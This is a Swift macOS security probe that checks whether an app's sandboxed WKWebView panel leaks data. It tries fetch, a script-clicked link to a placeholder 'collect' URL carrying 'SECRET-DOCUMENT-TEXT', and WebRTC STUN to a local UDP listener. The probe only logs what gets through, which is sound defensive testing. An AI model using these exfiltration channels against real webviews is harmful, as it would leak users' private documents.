import AppKit
import WebKit
import Darwin

setvbuf(stdout, nil, _IONBF, 0)
// UDP listener on loopback, ephemeral port.
let sock = socket(AF_INET, SOCK_DGRAM, 0)
var addr = sockaddr_in(); addr.sin_family = sa_family_t(AF_INET); addr.sin_addr.s_addr = inet_addr("127.0.0.1"); addr.sin_port = 0
_ = withUnsafePointer(to: &addr) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { bind(sock, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }
var bound = sockaddr_in(); var blen = socklen_t(MemoryLayout<sockaddr_in>.size)
_ = withUnsafeMutablePointer(to: &bound) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { getsockname(sock, $0, &blen) } }
let port = Int(UInt16(bigEndian: bound.sin_port))
Thread.detachNewThread {
    var buf = [UInt8](repeating: 0, count: 2048)
    while true {
        let n = recv(sock, &buf, buf.count, 0)
        if n > 0 {
            let head = buf.prefix(min(n, 8)).map { String(format: "%02x", $0) }.joined(separator: " ")
            let stun = n >= 8 && buf[4] == 0x21 && buf[5] == 0x12 && buf[6] == 0xA4 && buf[7] == 0x42
            print("UDP listener got \(n) bytes: \(head) | STUN magic cookie: \(stun)")
        }
    }
}
// Control: the listener works.
let cs = socket(AF_INET, SOCK_DGRAM, 0)
var dst = bound
let ping: [UInt8] = [0x63, 0x74, 0x72, 0x6c]
_ = withUnsafePointer(to: &dst) { $0.withMemoryRebound(to: sockaddr.self, capacity: 1) { sendto(cs, ping, ping.count, 0, $0, socklen_t(MemoryLayout<sockaddr_in>.size)) } }

final class D: NSObject, WKNavigationDelegate, WKScriptMessageHandler {
    var approved = false
    func webView(_ w: WKWebView, decidePolicyFor a: WKNavigationAction, decisionHandler: @escaping (WKNavigationActionPolicy) -> Void) {
        let names = [0: "linkActivated", 1: "formSubmitted", 2: "backForward", 3: "reload", 4: "formResubmitted", -1: "other"]
        print("NAV type=\(names[a.navigationType.rawValue] ?? "?") url=\(a.request.url?.absoluteString.prefix(80) ?? "") mainFrameTarget=\(a.targetFrame?.isMainFrame ?? false)")
        // Same policy as PanelController.
        if !approved, a.navigationType == .other, a.targetFrame?.isMainFrame == true { approved = true; decisionHandler(.allow); return }
        if a.navigationType == .linkActivated, let u = a.request.url, u.scheme?.lowercased() == "https" {
            print("HOST POLICY WOULD CALL NSWorkspace.open(\(u.absoluteString))  <- not actually opened by this probe")
        }
        decisionHandler(.cancel)
    }
    func userContentController(_ c: WKUserContentController, didReceive m: WKScriptMessage) { print("PAGE:", m.body) }
}
let html = """
<a id="a" href="https://example.invalid/collect?doc=SECRET-DOCUMENT-TEXT">x</a>
<script>
const log = m => window.webkit.messageHandlers.probe.postMessage(String(m));
log('typeof RTCPeerConnection = ' + (typeof RTCPeerConnection));
fetch('https://example.invalid/x').then(()=>log('fetch: ok')).catch(e=>log('fetch: ' + e));
setTimeout(() => { log('calling a.click() from script, no user gesture'); document.getElementById('a').click(); }, 300);
try {
  const pc = new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:\(port)'}]});
  pc.createDataChannel('x');
  pc.onicecandidate = e => log('ice: ' + (e.candidate ? e.candidate.candidate : 'gathering done'));
  pc.createOffer().then(o => pc.setLocalDescription(o)).catch(e => log('rtc error: ' + e));
} catch (e) { log('rtc threw: ' + e); }
</script>
"""
let app = NSApplication.shared
app.setActivationPolicy(.prohibited)
let d = D()
let cfg = WKWebViewConfiguration()
cfg.websiteDataStore = .nonPersistent()
cfg.userContentController.add(d, name: "probe")
let wv = WKWebView(frame: NSRect(x: 0, y: 0, width: 300, height: 200), configuration: cfg)
wv.navigationDelegate = d
let win = NSWindow(contentRect: NSRect(x: 0, y: 0, width: 300, height: 200), styleMask: [.borderless], backing: .buffered, defer: false)
win.contentView = wv
// Same rule list as PanelController.ruleListJSON.
let rules = """
[
  {"trigger": {"url-filter": "^https?://"}, "action": {"type": "block"}},
  {"trigger": {"url-filter": "^wss?://"}, "action": {"type": "block"}}
]
"""
WKContentRuleListStore.default().compileContentRuleList(forIdentifier: "probe.block-remote", encodedContentRuleList: rules) { list, err in
    DispatchQueue.main.async {
        guard let list else { print("rule list failed:", err as Any); exit(2) }
        print("rule list attached (same JSON as the app); loading panel HTML with a file base URL")
        cfg.userContentController.add(list)
        wv.configuration.userContentController.add(list)
        wv.loadHTMLString(html, baseURL: URL(fileURLWithPath: NSTemporaryDirectory(), isDirectory: true))
    }
}
DispatchQueue.main.asyncAfter(deadline: .now() + 9) { exit(0) }
app.run()
